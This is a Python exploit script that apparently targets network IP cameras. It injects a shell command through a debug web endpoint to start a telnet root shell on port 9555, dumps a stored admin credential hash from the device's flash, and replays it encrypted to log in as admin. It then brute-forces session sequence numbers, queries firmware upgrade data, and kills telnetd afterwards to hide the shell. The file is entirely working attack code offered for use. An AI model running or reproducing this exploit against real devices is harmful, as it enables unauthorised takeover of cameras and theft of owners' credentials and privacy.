import sys, time, socket, re, json, hashlib, requests
from Crypto.Cipher import DES
import mipc

def inject(ip, port, cmd):
    url = "http://%s:%d/ccm/ccm_debug_m.js?hfrom_handle=1&" % (ip, port) + mipc.obj_2_url(
        {"password": "x", "method": "update_wireless", "args": [cmd], "start": 0, "counts": 10, "size": 1024}, "&")
    return requests.get(url, timeout=12).text

def port_open(ip, p, t=2):
    s = socket.socket(); s.settimeout(t)
    try:
        s.connect((ip, p)); return True
    except Exception:
        return False
    finally:
        s.close()

def sp_shell(ip, cmd, timeout=15):
    s = socket.create_connection((ip, 9555), timeout=6)
    s.settimeout(1.5)
    time.sleep(0.4)
    try: s.recv(8192)
    except Exception: pass
    s.sendall(cmd.encode() + b"\n")
    buf = b""
    end = time.time() + timeout
    while time.time() < end:
        try:
            d = s.recv(65536)
            if not d: break
            buf += d
        except socket.timeout:
            break
    s.close()
    return re.sub(rb"\x1b\[[0-9;]*[A-Za-z]", b"", buf).decode("latin1", "replace")

def get_sn(ip, port):
    r = requests.get("http://%s:%d/ccm/ccm_info_get.js?hfrom_handle=1" % (ip, port), timeout=6)
    m = re.search(r'sn:"([^"]+)"', r.text)
    return m.group(1) if m else None

def main(ip, port):
    print("== target", ip, port, flush=True)
    sn = None
    try:
        sn = get_sn(ip, port)
    except Exception as e:
        print("  info err", type(e).__name__, flush=True)
    print("  sn:", sn, flush=True)
    if not sn:
        return

    print("  inject...", flush=True)
    try:
        print("  ", inject(ip, port, ";telnetd -p 9555 -l /bin/sh;#")[:100], flush=True)
    except Exception as e:
        print("  inject err", type(e).__name__, flush=True)
    time.sleep(1.2)
    if not port_open(ip, 9555):
        print("  9555 not open", flush=True)
        return

    out = sp_shell(ip, "hexdump -v -e '1/1 \"%02x\"' /mnt/mtd/ipc_data/dps/cacs/61646d696e02", timeout=8)
    hexs = re.sub(r"[^0-9a-fA-F]", "", out.split("61646d696e02")[-1] if "61646d696e02" in out else out)
    data = None
    try:
        raw = bytes.fromhex(hexs[:174])
        i = raw.find(b"AutoAdd")
        if i >= 16:
            data = raw[i - 16:i]
        else:
            data = raw[-16:]
    except Exception as e:
        print("  parse err", e, len(hexs), flush=True)
        return
    print("  md5:", data.hex(), flush=True)

    c = mipc.Cam(ip)
    c.dh(tries=3)
    key = hashlib.md5(c.share_key.encode()).digest()[:8]
    enc = DES.new(key, DES.MODE_CBC, iv=b"\x00" * 8).encrypt(data).hex()
    ok = False
    for user in (sn, "admin"):
        for seq in (1, 2, 3):
            nid = mipc.make_nid(seq, c.lid, c.share_key, 2)
            r = c.call("cacs_login_req", {"lid": c.lid, "nid": nid, "user": user, "pass": enc,
                                          "session_req": 1, "param": [{"name": "spv", "value": "v1"}]})
            d = r["data"]
            if d.get("result") == "":
                c.sid = d.get("sid"); c.seq = d.get("seq"); c.user = user
                ok = True
                break
            print("  login fail", user, d.get("result"), flush=True)
        if ok:
            break
    print("  login:", ok, flush=True)
    if not ok:
        return

    def call_auto(typ, data2):
        base = c.seq
        for jump in [0, 1, 2, 3, 5, 10, 50, 200, 1000, 3000]:
            for off in range(6):
                seq = base + jump + off
                dd = dict(data2)
                dd["sess"] = {"nid": mipc.make_nid(seq, c.sid, c.share_key, 0), "sn": sn}
                try:
                    r = c.call(typ, dd)
                except Exception:
                    continue
                ret = r.get("data", {}).get("ret", {})
                if ret.get("code") == "":
                    c.seq = seq
                    return r
                if ret.get("sub") != "InvalidSession":
                    return r
        return None

    r = call_auto("ccm_upgrade_get", {"check": 1, "lang": "en"})
    if r:
        d = r.get("data", {})
        print("  cur:", d.get("_cur_ver"), "valid:", d.get("_valid_ver"), "os:", d.get("os_ver"),
              "list:", d.get("valid_ver"), flush=True)
    else:
        print("  upgrade query failed", flush=True)
    sp_shell(ip, "killall telnetd", timeout=3)
    return r

if __name__ == "__main__":
    main(sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 80)
